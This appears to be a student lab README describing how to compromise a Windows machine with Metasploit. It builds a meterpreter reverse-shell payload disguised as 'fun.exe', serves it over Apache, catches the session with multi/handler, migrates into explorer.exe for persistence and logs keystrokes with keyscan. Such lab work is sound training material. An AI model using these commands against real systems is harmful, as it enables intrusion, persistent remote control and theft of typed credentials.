# Compromising-windows-using-Metasploit
Compromising windows using Metasploit
# Metasploit
Compromising windows using Metasploit

# AIM:

To Compromise windows using Metasploit .

## DESIGN STEPS:

### Step 1:

Install kali linux either in partition or virtual box or in live mode

### Step 2:

Investigate on the various categories of tools as follows:

### Step 3:

Open terminal and try execute some kali linux commands

## EXECUTION STEPS AND ITS OUTPUT:

Find the attackers ip address using ifconfig
## OUTPUT:
<img width="1909" height="824" alt="Green Terminal Network Interface Output" src="https://github.com/user-attachments/assets/37e41716-8fbf-4694-9338-f145cacdfa99" />




Create a malicious executable file fun.exe using msfvenom command
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.2 -f exe > fun.exe
## OUTPUT:

<img width="1787" height="372" alt="image" src="https://github.com/user-attachments/assets/9582a939-b15b-47e2-a58c-57f3e0e1713f" />


copy the fun.exe into the apache /var/www/html folder
## OUTPUT:

<img width="2170" height="725" alt="Terminal Payload Generation Output" src="https://github.com/user-attachments/assets/6428760b-e4c5-48e3-99a4-de53160603d9" />


Start apache server
sudo systemctl apache2 start
## OUTPUT:
<img width="1783" height="270" alt="image" src="https://github.com/user-attachments/assets/c9fe8155-a039-40a9-a547-e7e6969b4bf8" />



Check the status of apache2
## OUTPUT:


<img width="1532" height="703" alt="image" src="https://github.com/user-attachments/assets/58bb9402-2963-4ce0-977c-4fc0f6dfbc57" />


Invoke msfconsole:
## OUTPUT:



<img width="1460" height="1077" alt="Metasploit Console ASCII Honk" src="https://github.com/user-attachments/assets/12e9d915-eb6f-4a35-ac31-96cf4d5b3017" />


Type help or a question mark "?" to see the list of all available commands you can use inside msfconsole.
## OUTPUT:


<img width="925" height="971" alt="image" src="https://github.com/user-attachments/assets/c9d157b3-6317-4159-81d6-98bc0df3a781" />

Starting a command and control Server
use multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 0.0.0.0

## OUTPUT:



<img width="716" height="702" alt="image" src="https://github.com/user-attachments/assets/3c014aca-cc99-46d7-82e1-fbefc9813868" />

On the target Windows machine, open a Web browser and open this URL, replacing the IP address with the IP address of your Kali machine:
http://192.168.1.2/fun.exe  ( Replace IP address appropriately)
The file "fun.exe" downloads. 

## OUTPUT:


<img width="447" height="110" alt="image" src="https://github.com/user-attachments/assets/933d0748-3038-4253-979f-5860fbd67056" />

To see a list of processes, at the meterpreter > prompt, execute this command:
ps  ⇒ can see the fun.exe process running with pid 1156
## OUTPUT:


<img width="466" height="120" alt="image" src="https://github.com/user-attachments/assets/99ffd4bb-17a4-4d7a-abdb-86def8d75876" />

The Metasploit shell is running inside the "fun.exe" process. If the user closes that process, or logs off, the connection will be lost.
To become more persistent, we'll migrate to a process that will last longer.
Let's migrate to the winlogon process.
At the meterpreter > prompt, execute this command:

migrate -N explorer.exe
## OUTPUT:

<img width="703" height="672" alt="image" src="https://github.com/user-attachments/assets/85b94eed-122f-4d1e-9b6c-9067ed72fdf2" />

at meterpreter > prompt, execute this command:
netstat
A list of network connections appears, including one to a remote port of 4444, as highlighted in the image below.
Notice the "PID/Program name" value for this connection, which is redacted 

The target is now owned. Following are meterpreter commands for key capturing in the target machine
keyscan_start	Begins capturing keys typed in the target. On the Windows target, open Notepad and type in some text, such as your name.
## OUTPUT:


<img width="422" height="47" alt="image" src="https://github.com/user-attachments/assets/f83796a4-253f-4962-88ff-e3faf89ab09f" />



keyscan_dump	Shows the keystrokes captured so far
## OUTPUT:

<img width="557" height="126" alt="image" src="https://github.com/user-attachments/assets/0fc46f63-40e5-43b5-bc2d-f2ffff67e1f6" />


## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.


## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.
